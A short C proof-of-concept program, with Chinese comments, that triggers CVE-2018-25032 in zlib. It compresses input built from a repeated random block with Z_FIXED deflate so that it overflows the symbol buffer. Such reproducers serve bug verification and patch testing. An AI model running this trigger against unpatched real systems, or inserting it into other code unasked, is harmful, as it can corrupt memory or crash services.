/* CVE-2018-25032 触发程序：Z_FIXED 下大量「远距离 length/distance 对」压穿符号表。
 * 用法: ./poc < input.bin
 * 输入由 gen.py 生成：30000 字节随机块重复 300 次（周期 30000 < 最大允许距离 32506）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <zlib.h>

int main(int argc, char **argv) {
    size_t cap = 1 << 20, len = 0;
    unsigned char *in = malloc(cap);
    int c;
    while ((c = getchar()) != EOF) {
        if (len == cap) { cap *= 2; in = realloc(in, cap); }
        in[len++] = (unsigned char)c;
    }
    int level = argc > 1 ? atoi(argv[1]) : 9;
    int memLevel = argc > 2 ? atoi(argv[2]) : 8;
    z_stream s; memset(&s, 0, sizeof s);
    int ret = deflateInit2(&s, level, Z_DEFLATED, -15, memLevel, Z_FIXED);
    if (ret != Z_OK) { fprintf(stderr, "init failed %d\n", ret); return 2; }
    unsigned char *out = malloc(1 << 20);
    s.next_in = in; s.avail_in = (uInt)len;
    size_t total = 0;
    do {
        s.next_out = out; s.avail_out = 1 << 20;
        ret = deflate(&s, Z_FINISH);
        total += (1 << 20) - s.avail_out;
    } while (ret == Z_OK);
    fprintf(stderr, "ret=%d in=%zu out=%zu\n", ret, len, total);
    deflateEnd(&s);
    return 0;
}
